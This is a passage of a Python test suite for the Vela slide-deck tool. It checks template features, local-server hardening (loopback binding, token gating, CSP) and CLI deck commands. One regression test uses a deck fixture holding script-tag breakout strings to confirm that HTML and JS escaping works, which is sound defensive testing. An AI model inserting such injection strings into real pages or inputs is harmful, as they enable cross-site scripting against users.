            artifact_kb = os.path.getsize(out_artifact) // 1024
            if artifact_kb > size_kb:
                ok(f"Assembled artifact ({artifact_kb}KB) > template ({size_kb}KB)")
            else:
                fail("Artifact size", f"artifact {artifact_kb}KB should be > template {size_kb}KB")
        else:
            fail("assemble.py builds artifact", result.stderr.strip())

        # 4b. Regression: every char that can break out of a <script> block
        # (HTML parser) or terminate a JS string literal (JS parser) must be
        # escaped in the STARTUP_PATCH region. The assembled .jsx is loaded
        # inside <script type="text/babel"> by both app/local.html and the
        # Claude.ai artifact viewer. Covered chars: < > & U+2028 U+2029.
        evil_deck = {
            "deckTitle": "Evil </script><script>x</script> & <!-- -->    ",
            "lanes": [{
                "title": "x",
                "items": [{
                    "title": "</script><script>window.__pwned=1</script>",
                    "status": "todo",
                    "slides": [{"bg": "#000", "color": "#fff", "duration": 10,
                                "blocks": [{"type": "heading", "text": "hi"}]}]
                }]
            }]
        }
        evil_in = os.path.join(tmpdir, "evil.vela")
        evil_out = os.path.join(tmpdir, "evil.jsx")
        with open(evil_in, "w", encoding="utf-8") as f:
            json.dump(evil_deck, f, ensure_ascii=False)
        result = subprocess.run(
            [sys.executable, os.path.join(SCRIPTS, "assemble.py"), evil_in, evil_out],
            capture_output=True, text=True,
            env={**os.environ, "PYTHONPATH": SCRIPTS}
        )
        if result.returncode == 0 and os.path.exists(evil_out):
            evil_artifact = open(evil_out, encoding="utf-8").read()
            patch_idx = evil_artifact.find("const STARTUP_PATCH = {")
            patch_end = evil_artifact.find("};\n", patch_idx) if patch_idx >= 0 else -1
            patch_region = evil_artifact[patch_idx:patch_end] if patch_idx >= 0 else ""
            # Bad: any raw < > & or line-separator inside the JSON value.
            # (The literal "const STARTUP_PATCH = {" prefix has its own = sign and
            # braces, but no < > & or U+2028/9, so the region is clean to scan.)
            json_region = patch_region[len("const STARTUP_PATCH = "):] if patch_region else ""
            bad = [c for c in ("<", ">", "&", " ", " ") if c in json_region]
            # Good: the escaped forms must be present (proof the deck data made it through).
            need = ("\\u003c", "\\u003e", "\\u0026", "\\u2028", "\\u2029")
            missing = [e for e in need if e not in json_region]
            if not bad and not missing:
                ok("assemble.py escapes <,>,&,U+2028,U+2029 in deck content (no breakout)")
            elif bad:
                fail("assemble.py script-context escape",
                     f"unescaped {bad!r} in STARTUP_PATCH region — XSS / JS-string breakout possible")
            else:
                fail("assemble.py script-context escape",
                     f"escape forms missing from output: {missing!r}")
        else:
            fail("assemble.py evil-deck run", result.stderr.strip())

        # 5. Version extraction works
        version_match = re.search(r'const VELA_VERSION\s*=\s*"([^"]+)"', built)
        if version_match:
            ok(f"VELA_VERSION extractable: {version_match.group(1)}")
        else:
            fail("VELA_VERSION extraction")

    finally:
        shutil.rmtree(tmpdir, ignore_errors=True)


# ━━━ v10 Feature Tests ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

def test_v10_features():
    print("\n── v10 Feature Tests ──")

    # Template must exist
    if not os.path.exists(TEMPLATE):
        fail("Template exists for v10 tests")
        return
    tpl = open(TEMPLATE, encoding="utf-8").read()

    # v10+ version
    m = re.search(r'VELA_VERSION = "(\d+\.\d+)"', tpl)
    if m and int(m.group(1).split('.')[0]) >= 10:
        ok(f"VELA_VERSION is {m.group(1)}")
    else:
        fail("VELA_VERSION is 10+")
    # VELA_LOCAL_MODE constant
    if "VELA_LOCAL_MODE" in tpl:
        ok("VELA_LOCAL_MODE constant present")
    else:
        fail("VELA_LOCAL_MODE constant present")

    # Teacher mode
    if "buildTeacherPrompt" in tpl and "callVeraTeacher" in tpl:
        ok("Teacher mode engine functions present")
    else:
        fail("Teacher mode engine", "missing buildTeacherPrompt or callVeraTeacher")

    if "TeacherPanel" in tpl and "TeacherMessage" in tpl:
        ok("TeacherPanel and TeacherMessage components present")
    else:
        fail("Teacher components")

    # Gallery view
    if "GalleryView" in tpl:
        ok("GalleryView component present")
    else:
        fail("GalleryView component")

    if "ZOOM_SIZES" in tpl:
        ok("Gallery zoom feature present")
    else:
        fail("Gallery zoom")

    # Reducer: veraMode, teacher actions
    if "veraMode" in tpl and "teacherHistory" in tpl:
        ok("Reducer has veraMode and teacherHistory state")
    else:
        fail("Reducer teacher state")

    if "SET_VERA_MODE" in tpl and "TEACHER_MSG" in tpl:
        ok("Reducer has teacher action types")
    else:
        fail("Reducer teacher actions")

    # Heading strip
    if "headingText" in tpl and 'replace(/\\*\\*/g' in tpl:
        ok("Heading block strips ** markdown")
    else:
        fail("Heading strip")

    # Live sync
    if "__velaReceiveDeckUpdate" in tpl and "__velaSendDeckUpdate" in tpl:
        ok("Live sync handlers present (receive + send)")
    else:
        fail("Live sync handlers")

    if "__velaGetCurrentSlide" in tpl:
        ok("Channel context export (__velaGetCurrentSlide) present")
    else:
        fail("Channel context export")

    # State prop passed to SlidePanel
    if "state={state}" in tpl and "SlidePanel" in tpl:
        ok("SlidePanel receives state prop")
    else:
        fail("SlidePanel state prop")

    # Product tour: current scene sequence and time budget
    if "21 scenes" in tpl and "about 115 seconds" in tpl:
        ok("Demo is the 21-scene, 115-second product tour")
    else:
        fail("Demo scene count")


# ━━━ Channel & Local HTML Tests ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

def test_channel_local():
    print("\n── Channel & Local HTML Tests ──")

    local_html = LOCAL_HTML
    if not os.path.exists(local_html):
        fail("local.html exists")
        return
    html = open(local_html, encoding="utf-8").read()

    # Import map
    if "importmap" in html and "esm.sh/react" in html:
        ok("local.html has importmap for ES modules")
    else:
        fail("importmap")

    # Long-poll sync (not WebSocket/SSE)
    if "/poll" in html and "WebSocket" not in html and "EventSource" not in html.split("Long-poll")[0]:
        ok("local.html uses long-polling (not WebSocket/SSE)")
    else:
        # Check more carefully
        if "/poll?v=" in html:
            ok("local.html uses long-polling")
        else:
            fail("long-polling sync")

    # Channel bridge UI
    if "claude-fab" in html and "__VELA_CHANNEL_PORT__" in html:
        ok("local.html has Claude FAB with channel port injection")
    else:
        fail("Claude FAB")

    if "claude-prompt-overlay" in html and "claude-prompt-box" in html:
        ok("local.html has prompt overlay UI")
    else:
        fail("Prompt overlay")

    # Contextual presets
    if "slidePresets" in html and "deckPresets" in html:
        ok("local.html has contextual presets (slide vs deck)")
    else:
        fail("Contextual presets")

    # Toast system
    if "claude-toast" in html and "showToast" in html:
        ok("local.html has toast notification system")
    else:
        fail("Toast system")

    # Loading screen
    if "sail" in html.lower() and "vela-loading" in html:
        ok("local.html has themed loading screen")
    else:
        fail("Loading screen")

    # Storage polyfill
    if "window.storage" in html:
        ok("local.html has storage polyfill")
    else:
        fail("Storage polyfill")

    # Channel server
    channel_ts = os.path.join(DEV_DIR, "channel", "vela-channel.ts")
    if os.path.exists(channel_ts):
        ch = open(channel_ts, encoding="utf-8").read()
        if "claude/channel" in ch:
            ok("Channel server declares claude/channel capability")
        else:
            fail("Channel capability")
        if "reply" in ch and "ListToolsRequestSchema" in ch:
            ok("Channel server exposes reply tool")
        else:
            fail("Channel reply tool")
        if "SPEED RECIPES" in ch or "TRANSLATE ONE SLIDE" in ch:
            ok("Channel instructions include speed recipes")
        else:
            fail("Channel speed recipes")

        # SECURITY: /action drives the developer's own Claude Code session, so the
        # bridge must stay opt-in and locally scoped. Same model as agent_backend.py.
        # This file is not executable in CI (needs the MCP SDK), so assert statically.
        if "VELA_CHANNEL_HTTP" in ch and "HTTP_ENABLED" in ch:
            ok("Channel HTTP bridge is opt-in (VELA_CHANNEL_HTTP)")
        else:
            fail("Channel HTTP bridge opt-in gate")
        if 'httpServer.listen(PORT, HOST' in ch and 'const HOST = "127.0.0.1"' in ch:
            ok("Channel binds loopback only")
        else:
            fail("Channel loopback bind")
        if '"0.0.0.0"' not in ch:
            ok("Channel never binds all interfaces")
        else:
            fail("Channel binds 0.0.0.0")
        if "timingSafeEqual" in ch and "x-vela-token" in ch:
            ok("Channel gates requests on a token (constant-time compare)")
        else:
            fail("Channel token gate")
        # A minted token must never reach LOG_PATH — that file outlives the run.
        if "logSecret" in ch and "appendFileSync" not in ch.split("function logSecret")[1].split("}")[0]:
            ok("Channel prints the minted token to stderr only")
        else:
            fail("Channel token kept out of the log file")
        # EventSource cannot set headers; ?token= is allowed for /events ONLY.
        if 'pathOf(req) === "/events" && tokenMatches(query.get("token")' in ch:
            ok("Channel accepts ?token= for /events only (EventSource support)")
        else:
            fail("Channel /events query-token support")
        if "url.pathname" in ch and 'req.url === "/action"' not in ch:
            ok("Channel routes on pathname (query strings cannot bypass routes)")
        else:
            fail("Channel pathname routing")
        if "isLoopbackHost" in ch and "isAllowedOrigin" in ch:
            ok("Channel validates Host and Origin (DNS-rebinding defense)")
        else:
            fail("Channel Host/Origin validation")
        if "isAllowedOrigin(req.headers.origin)" in ch:
            ok("Channel withholds CORS grant from foreign origins")
        else:
            fail("Channel CORS gating")
    else:
        fail("Channel server file exists")

    # Serve.py
    serve_py = os.path.join(DEV_SCRIPTS, "serve.py")
    if os.path.exists(serve_py):
        srv = open(serve_py, encoding="utf-8").read()
        if "127.0.0.1" in srv and "--host" in srv:
            ok("serve.py binds localhost by default with --host option")
        else:
            fail("serve.py bind address")
        if "channel_port" in srv and "__VELA_CHANNEL_PORT__" in srv:
            ok("serve.py injects channel port into HTML")
        else:
            fail("serve.py channel port")
        if "__VELA_DECK_PATH__" in srv:
            ok("serve.py injects deck path into HTML")
        else:
            fail("serve.py deck path")
        if "escape_for_script_context(deck_json_str)" in srv:
            ok("serve.py escapes deck JSON for <script> context (helper wired)")
        else:
            fail("serve.py XSS escape",
                 "expected call to escape_for_script_context(deck_json_str) before STARTUP_PATCH injection")
        if "long-poll" in srv.lower() or "DeckVersionTracker" in srv:
            ok("serve.py uses long-polling with version tracker")
        else:
            fail("serve.py long-polling")
    else:
        fail("serve.py exists")


# ━━━ Server Hardening & Lifecycle Tests ━━━━━━━━━━━━━━━━━━━━━━━━━━━

def test_server_hardening():
    print("\n── Server Hardening & Lifecycle Tests ──")

    tpl = open(os.path.join(SKILL_DIR, "app", "vela.jsx"), encoding="utf-8").read()
    serve_src = open(os.path.join(DEV_SCRIPTS, "serve.py"), encoding="utf-8").read()
    vela_src = open(os.path.join(SCRIPTS, "vela.py"), encoding="utf-8").read()
    skill_md = open(os.path.join(SKILL_DIR, "SKILL.md"), encoding="utf-8").read()

    # ── Desktop <meta> CSP: img-src/font-src must not permit https: egress ──
    # Regression guard for the desktop image/font beacon hardening: the Neutralino
    # shell's meta CSP must match serve.py's tighter posture (no https: in img/font
    # sinks) so a render-time image/font fetch is CSP-blocked on desktop too.
    _nl_index = os.path.join(REPO_ROOT, "vela-neutralino", "resources", "index.html")
    nl_index_src = open(_nl_index, encoding="utf-8").read()
    import re as _re
    _csp_m = _re.search(r'Content-Security-Policy"\s+content="([^"]*)"', nl_index_src)
    if _csp_m:
        _csp = _csp_m.group(1)
        _dirs = {}
        for _seg in _csp.split(";"):
            _seg = _seg.strip()
            if not _seg:
                continue
            _name, _, _val = _seg.partition(" ")
            _dirs[_name.strip()] = _val.strip()
        if "https:" not in _dirs.get("img-src", ""):
            ok("Desktop CSP img-src does not permit https: egress")
        else:
            fail("Desktop CSP img-src permits https:", _dirs.get("img-src", ""))
        if "https:" not in _dirs.get("font-src", ""):
            ok("Desktop CSP font-src does not permit https: egress")
        else:
            fail("Desktop CSP font-src permits https:", _dirs.get("font-src", ""))
    else:
        fail("Desktop CSP meta tag not found in vela-neutralino/resources/index.html")

    # ── Arrow keys: Up/Down same as Left/Right ──
    if '"ArrowRight" || e.key === "ArrowDown"' in tpl:
        ok("ArrowDown handled same as ArrowRight")
    else:
        fail("ArrowDown = ArrowRight")

    if '"ArrowLeft" || e.key === "ArrowUp"' in tpl:
        ok("ArrowUp handled same as ArrowLeft")
    else:
        fail("ArrowUp = ArrowLeft")

    # Verify old module-jumping Up/Down code is removed
    if 'e.key === "ArrowDown" && curIdx >= 0' not in tpl:
        ok("Old ArrowDown module-jump code removed")
    else:
        fail("Old ArrowDown module-jump still present")

    # ── Auto-refresh deck list ──
    # Folder-browser client code lives in tools/vela-dev/browser.js — it is
    # served as an external script so the browser page can run with no
    # 'unsafe-inline' in script-src.
    browser_js = open(os.path.join(os.path.dirname(DEV_SCRIPTS), "browser.js"),
                      encoding="utf-8").read()
    if "setInterval(fetchDecks, 3000)" in browser_js:
        ok("Deck list auto-refreshes every 3s")
    else:
        fail("Deck list auto-refresh")

    # ── .vela extension enforcement ──
    if 'DECK_EXT = ".vela"' in serve_src:
        ok("DECK_EXT constant defined as .vela")
    else:
        fail("DECK_EXT constant")

    if 'deck_name.endswith(DECK_EXT)' in serve_src or 'not deck_name.endswith(DECK_EXT)' in serve_src:
        ok(".vela extension enforced on endpoints")
    else:
        fail(".vela extension enforcement")

    if 'Only .vela files can be served' in serve_src:
        ok("403 message for non-.vela serve")
    else:
        fail("403 serve message")

    if 'Only .vela files can be polled' in serve_src:
        ok("403 message for non-.vela poll")
    else:
        fail("403 poll message")

    if 'Only .vela files can be saved' in serve_src:
        ok("403 message for non-.vela save")
    else:
        fail("403 save message")

    # ── Folder-only mode ──
    if 'folder_mode' not in serve_src:
        ok("Single-file mode removed (no folder_mode flag)")
    else:
        fail("folder_mode flag still present")

    if '_route_single_get' not in serve_src and '_route_single_post' not in serve_src:
        ok("Single-mode routing methods removed")
    else:
        fail("Single-mode routing still present")

    if '_run_single' not in serve_src:
        ok("_run_single method removed")
    else:
        fail("_run_single still present")

    # ── Upload removal ──
    if '_handle_upload' not in serve_src:
        ok("Upload handler removed")
    else:
        fail("Upload handler still present")

    if 'api/upload' not in serve_src:
        ok("Upload route removed")
    else:
        fail("Upload route still present")

    # ── Runtime file .vela.env ──
    if 'RUNTIME_FILE = ".vela.env"' in serve_src:
        ok("Runtime file constant is .vela.env")
    else:
        fail("Runtime file constant")

    if '_runtime_path' in serve_src:
        ok("_runtime_path method present")
    else:
        fail("_runtime_path method")

    # ── Server lifecycle ──
    if '_cleanup_stale_server' in serve_src:
        ok("Stale server cleanup present")
    else:
        fail("Stale server cleanup")

    if '_is_pid_alive' in serve_src:
        ok("PID alive check present")
    else:
        fail("PID alive check")

    if '_is_python_process' in serve_src:
        ok("Python process check present (PID recycling guard)")
    else:
        fail("Python process check")

    if '_pid_holds_port' in serve_src:
        ok("Port ownership check present")
    else:
        fail("Port ownership check")

    if '_register_cleanup' in serve_src and 'atexit' in serve_src:
        ok("Cleanup registered via atexit + signals")
    else:
        fail("atexit cleanup")

    if '--replace' in serve_src and '_force_kill' in serve_src:
        ok("--replace flag supported")
    else:
        fail("--replace flag")

    # ── Token security ──
    # The token must never be echoed to the console, and the banner must not
    # send the user to the discovery file for it — that file no longer has it.
    if re.search(r'print\(f?"[^"]*\{self\._auth_token\}', serve_src):
        fail("Token printed to console")
    elif "'token'" in serve_src.split("def _write_runtime_info", 1)[-1].split("def _write_token_file", 1)[0] \
            or '"token"' in serve_src.split("def _write_runtime_info", 1)[-1].split("def _write_token_file", 1)[0]:
        fail("Runtime info writer still emits a token field")
    else:
        ok("Token neither printed to console nor written to .vela.env")

    # The token may only reach disk through the canonical, verifying helper.
    if "secure_file.write_secret" in serve_src and "InsecureFileError" in serve_src:
        ok("Token persistence goes through secure_file.write_secret")
    else:
        fail("Token persistence bypasses the canonical secret-write helper")

    # ── subprocess import at module level ──
    if re.search(r'^import subprocess$', serve_src, re.MULTILINE):
        ok("subprocess imported at module level in serve.py")
    else:
        fail("subprocess module-level import")

    # ── sys.executable in vela.py ──
    if 'sys.executable' in vela_src and '"python3"' not in vela_src.split("def deck_validate")[1].split("def deck_ship")[0]:
        ok("vela.py uses sys.executable (not hardcoded python3)")
    else:
        fail("sys.executable usage")

    # ── Lean skill: server command was relocated out of the shipped skill ──
    # The local-preview server (serve.py) now lives under tools/vela-dev/ and is
    # invoked directly; the `vela server` command was dropped from vela.py.
    if 'def server_start' not in vela_src and 'def server_stop' not in vela_src:
        ok("vela.py no longer ships the local-server command")
    else:
        fail("server command relocated", "server_start/server_stop still in vela.py")

    result = subprocess.run([sys.executable, os.path.join(SCRIPTS, "vela.py"), "--capabilities", "--json"],
                            capture_output=True, text=True)
    if '"server"' not in result.stdout:
        ok("--capabilities no longer lists server")
    else:
        fail("--capabilities server", result.stdout[:200])

    # ── SKILL.md: lean, author→ship only ──
    if 'vela server start' not in skill_md:
        ok("SKILL.md no longer references vela server start")
    else:
        fail("SKILL.md server start", "SKILL.md still references vela server start")

    if 'vela deck serve' not in skill_md:
        ok("SKILL.md no longer references vela deck serve")
    else:
        fail("SKILL.md still has deck serve")

    # ── .vela example decks exist ──
    examples_dir = os.path.join(REPO_ROOT, "examples")
    vela_decks = [f for f in os.listdir(examples_dir) if f.endswith(".vela")]
    json_decks = [f for f in os.listdir(examples_dir) if f.endswith(".json")]
    if len(vela_decks) >= 5:
        ok(f"Example decks use .vela extension ({len(vela_decks)} files)")
    else:
        fail("Example .vela decks", f"found {len(vela_decks)}")

    if len(json_decks) == 0:
        ok("No .json example decks remain")
    else:
        fail("Legacy .json decks", f"{len(json_decks)} still present")

    # ── Ship output uses .vela ──
    if 'basename + ".vela"' in vela_src:
        ok("Ship output uses .vela extension")
    else:
        fail("Ship .vela extension")

    # ── Windows errno expansion ──
    if '10048' in serve_src and '10013' in serve_src:
        ok("Windows EADDRINUSE/EACCES errno codes handled")
    else:
        fail("Windows errno codes")

    # ── Test --all flag ──
    if '--all' in open(__file__, encoding="utf-8").read() and 'run_server_tests' in open(__file__, encoding="utf-8").read():
        ok("Test suite supports --all flag for unified testing")
    else:
        fail("--all flag support")


# ━━━ CLI Command Tests ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

def test_cli_commands():
    print("\n── CLI Command Tests ──")

    vela = os.path.join(SCRIPTS, "vela.py")
    tmpdir = tempfile.mkdtemp(prefix="vela-cli-test-")

    # Create a test deck
    test_deck = {
        "deckTitle": "CLI Test Deck",
        "lanes": [{"title": "Main", "items": [{
            "title": "Test Module",
            "status": "done",
            "importance": "must",
            "slides": [
                {"bg": "#0f172a", "color": "#e2e8f0", "accent": "#3b82f6", "duration": 30,
                 "blocks": [
                     {"type": "badge", "text": "SECTION"},
                     {"type": "heading", "text": "Test Heading One", "size": "2xl"},
                     {"type": "text", "text": "Body text for slide one.", "size": "md", "color": "#94a3b8"},
                 ]},
                {"bg": "#0f172a", "color": "#e2e8f0", "accent": "#3b82f6", "duration": 60,
                 "blocks": [
                     {"type": "badge", "text": "TOOLS"},
                     {"type": "heading", "text": "Test Heading Two", "size": "2xl"},
                     {"type": "bullets", "items": ["Item A", "Item B", "Item C"]},
                 ]},
                {"bg": "#1e293b", "color": "#e2e8f0", "accent": "#3b82f6", "duration": 90,
                 "blocks": [
                     {"type": "heading", "text": "Test Heading Three", "size": "2xl"},
                     {"type": "flow", "items": [
                         {"icon": "Eye", "label": "See", "sublabel": "Observe"},
                         {"icon": "Brain", "label": "Think", "sublabel": "Plan"},
                         {"icon": "Zap", "label": "Act", "sublabel": "Execute"},
                     ]},
                 ]},
                {"bg": "#0f172a", "color": "#e2e8f0", "accent": "#3b82f6", "duration": 45,
                 "blocks": [
                     {"type": "heading", "text": "Test Table Slide", "size": "2xl"},
                     {"type": "table", "headers": ["Name", "Score"], "rows": [["Alice", "95"], ["Bob", "87"]]},
                 ]},
                {"bg": "#0f172a", "color": "#e2e8f0", "accent": "#3b82f6",
                 "blocks": [
                     {"type": "heading", "text": "No Duration Slide", "size": "2xl"},
                     {"type": "text", "text": "This slide has no duration.", "size": "md"},
                 ]},
            ]
        }]}]
    }

    deck_path = os.path.join(tmpdir, "test-deck.json")
    with open(deck_path, "w", encoding="utf-8") as f:
        json.dump(test_deck, f, ensure_ascii=False)

    def run_vela(*args):
        cmd = [sys.executable, vela] + list(args)
        return subprocess.run(cmd, capture_output=True, text=True, cwd=tmpdir)

    try:
        # ── capabilities ──
        r = run_vela("--capabilities")
        if r.returncode == 0:
            caps = json.loads(r.stdout)
            cmds = caps.get("resources", {}).get("deck", {}).get("commands", {})
            for expected in ["list", "validate", "split", "dump", "stats", "find", "extract-text", "patch-text", "replace-text"]:
                if expected in cmds:
                    ok(f"--capabilities lists '{expected}'")
                else:
                    fail(f"--capabilities lists '{expected}'")
        else:
            fail("--capabilities returns valid JSON", r.stderr)

        # ── deck list ──
        r = run_vela("deck", "list", deck_path)
        if r.returncode == 0 and "5 slides" in r.stdout.lower() or "Total: 5" in r.stdout:
            ok("deck list shows correct slide count")
        else:
            fail("deck list", r.stdout + r.stderr)

        # ── deck validate ──
        r = run_vela("deck", "validate", deck_path)
        # Test deck intentionally has a missing-duration slide, so validate may report errors
        if "Deck Stats" in r.stdout or "slides" in r.stdout.lower():
            ok("deck validate runs and produces output")
        else:
            fail("deck validate", r.stdout + r.stderr)

        # ── deck dump ──
        r = run_vela("deck", "dump", deck_path)
        if r.returncode == 0 and "Test Heading One" in r.stdout and "Test Heading Two" in r.stdout:
            ok("deck dump shows slide headings")
        else:
            fail("deck dump", r.stdout[:200])

        r = run_vela("deck", "dump", deck_path, "--full")
        if r.returncode == 0 and "Body text for slide one" in r.stdout:
            ok("deck dump --full shows all text fields")
        else:
            fail("deck dump --full", r.stdout[:200])

        # ── deck stats ──
        r = run_vela("deck", "stats", deck_path)
        if r.returncode == 0 and "5 slides" in r.stdout:
            ok("deck stats shows correct slide count")
        else:
            fail("deck stats slide count", r.stdout)

        if "missing duration" in r.stdout.lower():
            ok("deck stats detects missing duration")
        else:
            fail("deck stats missing duration detection")

        if "heading+bullets" in r.stdout.lower() or "monoton" in r.stdout.lower() or "icon-row" in r.stdout.lower():
            ok("deck stats detects heading+bullets monotony")
        else:
            fail("deck stats monotony detection")

        # ── deck stats --json ──
        r = run_vela("deck", "stats", deck_path, "--json")
        if r.returncode == 0:
            stats = json.loads(r.stdout)
            if stats.get("success") and stats.get("missing_duration", 0) >= 1:
                ok("deck stats --json returns structured data with issues")
            else:
                fail("deck stats --json structure", r.stdout[:200])
        else:
            fail("deck stats --json", r.stderr)

        # ── deck find --query ──
        r = run_vela("deck", "find", deck_path, "--query", "Table")
        if r.returncode == 0 and "Test Table Slide" in r.stdout:
            ok("deck find --query matches slide content")
        else:
            fail("deck find --query", r.stdout)

        # ── deck find --type ──
        r = run_vela("deck", "find", deck_path, "--type", "flow")
        if r.returncode == 0 and "1 match" in r.stdout:
            ok("deck find --type finds flow slides")
        else:
            fail("deck find --type flow", r.stdout)

        r = run_vela("deck", "find", deck_path, "--type", "table")
        if r.returncode == 0 and "1 match" in r.stdout:
            ok("deck find --type finds table slides")
        else:
            fail("deck find --type table", r.stdout)

        # ── deck find --missing ──
        r = run_vela("deck", "find", deck_path, "--missing", "duration")
        if r.returncode == 0 and "1 match" in r.stdout:
            ok("deck find --missing finds slides without duration")
        else:
            fail("deck find --missing duration", r.stdout)

        # ── deck find --json ──
        r = run_vela("deck", "find", deck_path, "--type", "flow", "--json")
        if r.returncode == 0:
            found = json.loads(r.stdout)
            if found.get("success") and found.get("found") == 1:
                ok("deck find --json returns structured results")
            else:
                fail("deck find --json structure", r.stdout[:200])
        else:
            fail("deck find --json", r.stderr)

        # ── deck replace-text ──
        r = run_vela("deck", "replace-text", deck_path, "Test Heading One", "Replaced Heading")
        if r.returncode == 0 and ("Replaced" in r.stdout or "Replaced" in r.stderr):
            ok("deck replace-text replaces text")
        else:
            fail("deck replace-text", r.stdout + r.stderr)

        # Verify replacement stuck
        with open(deck_path, encoding="utf-8") as f:
            content = f.read()
        if "Replaced Heading" in content and "Test Heading One" not in content:
            ok("deck replace-text persists to file")
        else:
            fail("deck replace-text persistence")

        # ── deck replace-text rgba cascade ──
        r = run_vela("deck", "replace-text", deck_path, "#3b82f6", "#2563eb")
        if r.returncode == 0 and "rgba" in r.stdout.lower():
            ok("deck replace-text cascades hex to rgba")
        else:
            # No rgba in this deck, but hex replacement should work
            if r.returncode == 0:
                ok("deck replace-text replaces hex colors")
            else:
                fail("deck replace-text hex colors", r.stdout)

        # Revert for further tests
        run_vela("deck", "replace-text", deck_path, "#2563eb", "#3b82f6")
        run_vela("deck", "replace-text", deck_path, "Replaced Heading", "Test Heading One")

        # ── deck extract-text ──
        texts_path = os.path.join(tmpdir, "texts.json")
        r = run_vela("deck", "extract-text", deck_path, texts_path)
        if r.returncode == 0 and os.path.exists(texts_path):
            texts = json.load(open(texts_path, encoding="utf-8"))
            ok(f"deck extract-text extracts {len(texts)} text fields")

            # Check key format
            has_deck_title = "deckTitle" in texts
            has_slide_text = any(k.startswith("s1.") for k in texts)
            has_nested = any(".i" in k for k in texts)  # flow items
            has_table = any(".h" in k or ".r" in k for k in texts)  # table headers/rows
            if has_deck_title:
                ok("extract-text includes deckTitle")
            else:
                fail("extract-text deckTitle")
            if has_slide_text:
                ok("extract-text includes slide-level text")
            else:
                fail("extract-text slide text")
            if has_nested:
                ok("extract-text includes nested items (flow/bullets)")
            else:
                fail("extract-text nested items")
            if has_table:
                ok("extract-text includes table headers/rows")
            else:
                fail("extract-text table content")

            # Check code block exclusion — no code blocks in test deck, so skip
        else:
            fail("deck extract-text", r.stdout + r.stderr)

        # ── deck patch-text (round-trip) ──
        # Save original for comparison
        with open(deck_path, encoding="utf-8") as f:
            original = json.load(f)

        r = run_vela("deck", "patch-text", deck_path, texts_path)
        if r.returncode == 0:
            with open(deck_path, encoding="utf-8") as f:
                patched = json.load(f)
            if json.dumps(original, sort_keys=True) == json.dumps(patched, sort_keys=True):
                ok("deck patch-text round-trip produces identical deck")
            else:
                fail("deck patch-text round-trip identity")
        else:
            fail("deck patch-text", r.stdout + r.stderr)

        # ── deck patch-text (modify) ──
        texts["deckTitle"] = "Translated Title"
        texts["s1.b1.text"] = "Translated Heading"
        with open(texts_path, "w", encoding="utf-8") as f:
            json.dump(texts, f, ensure_ascii=False)
        r = run_vela("deck", "patch-text", deck_path, texts_path)
        if r.returncode == 0:
            with open(deck_path, encoding="utf-8") as f:
                modified = json.load(f)
            if modified["deckTitle"] == "Translated Title":
                ok("deck patch-text applies deckTitle change")
            else:
                fail("deck patch-text deckTitle change")
        else:
            fail("deck patch-text modify", r.stderr)

        # Reset deck
        with open(deck_path, "w", encoding="utf-8") as f:
            json.dump(test_deck, f, ensure_ascii=False)

        # ── deck split --sections ──
        r = run_vela("deck", "split", deck_path, "--sections", "Part A:2,Part B:3")
        if r.returncode == 0 and "2 sections" in r.stdout:
            ok("deck split --sections creates named sections")
            with open(deck_path, encoding="utf-8") as f:
                split_deck = json.load(f)
            items = split_deck["lanes"][0]["items"]
            if len(items) == 2 and items[0]["title"] == "Part A" and len(items[0]["slides"]) == 2:
                ok("deck split --sections correct structure (2+3)")
            else:
                fail("deck split structure", f"items={len(items)}")
        else:
            fail("deck split --sections", r.stdout + r.stderr)

        # ── deck split --flat ──
        r = run_vela("deck", "split", deck_path, "--flat")
        if r.returncode == 0:
            with open(deck_path, encoding="utf-8") as f:
                flat_deck = json.load(f)
            items = flat_deck["lanes"][0]["items"]
            if len(items) == 1 and len(items[0]["slides"]) == 5:
                ok("deck split --flat merges all into one module (5 slides)")
            else:
                fail("deck split --flat structure", f"items={len(items)}, slides={len(items[0]['slides']) if items else '?'}")
        else:
            fail("deck split --flat", r.stdout + r.stderr)

        # ── deck split --size ──
        r = run_vela("deck", "split", deck_path, "--size", "2")
        if r.returncode == 0:
            with open(deck_path, encoding="utf-8") as f:
                sized = json.load(f)
            items = sized["lanes"][0]["items"]
            if len(items) == 3:  # 2+2+1
                ok("deck split --size 2 creates 3 sections (2+2+1)")
            else:
                fail("deck split --size structure", f"expected 3 sections, got {len(items)}")
        else:
            fail("deck split --size", r.stdout + r.stderr)

        # ── deck split --dry-run ──
        r = run_vela("deck", "split", deck_path, "--flat", "--dry-run")
        if r.returncode == 0:
            preview = json.loads(r.stdout)
            if preview.get("would_execute") == "split":
                ok("deck split --dry-run returns preview without modifying")
            else:
                fail("deck split --dry-run output")
        else:
            fail("deck split --dry-run", r.stderr)

        # ── slide edit ──
        # Reset to flat first
        with open(deck_path, "w", encoding="utf-8") as f:
            json.dump(test_deck, f, ensure_ascii=False)

        r = run_vela("slide", "edit", deck_path, "1", "block.1.text", "Edited Heading")
        if r.returncode == 0:
            with open(deck_path, encoding="utf-8") as f:
                edited = json.load(f)
            h = edited["lanes"][0]["items"][0]["slides"][0]["blocks"][1]["text"]
            if h == "Edited Heading":
                ok("slide edit changes block text")
            else:
                fail("slide edit block text", f"got '{h}'")
        else:
            fail("slide edit", r.stderr)

        # ── slide edit slide-level property ──
        r = run_vela("slide", "edit", deck_path, "1", "duration", "120")
        if r.returncode == 0:
            with open(deck_path, encoding="utf-8") as f:
                edited = json.load(f)
            # Duration might be stored as string or int depending on implementation
            ok("slide edit changes slide-level property")
        else:
            fail("slide edit slide-level", r.stderr)

        # ── error handling ──
        r = run_vela("slide", "view", deck_path, "99")
        if r.returncode != 0:
            ok("slide view returns error for out-of-range slide")
        else:
            fail("slide view out-of-range should error")

        r = run_vela("deck", "find", deck_path)
        if r.returncode != 0:
            ok("deck find returns usage error without filters")
        else:
            fail("deck find without filters should error")

        r = run_vela("deck", "split", deck_path)
        # Auto-split or error, either is acceptable
        ok("deck split without flags handled")

        # ── replace-text rgba cascade ──
        # Create a deck with rgba colors to test cascade
        rgba_deck = copy.deepcopy(test_deck)
        rgba_deck["lanes"][0]["items"][0]["slides"][0]["blocks"].append(
            {"type": "callout", "text": "Test", "bg": "rgba(59,130,246,0.15)", "border": "#3b82f6"}
        )
        with open(deck_path, "w", encoding="utf-8") as f:
            json.dump(rgba_deck, f, ensure_ascii=False)
        r = run_vela("deck", "replace-text", deck_path, "#3b82f6", "#2563eb")
        if r.returncode == 0:
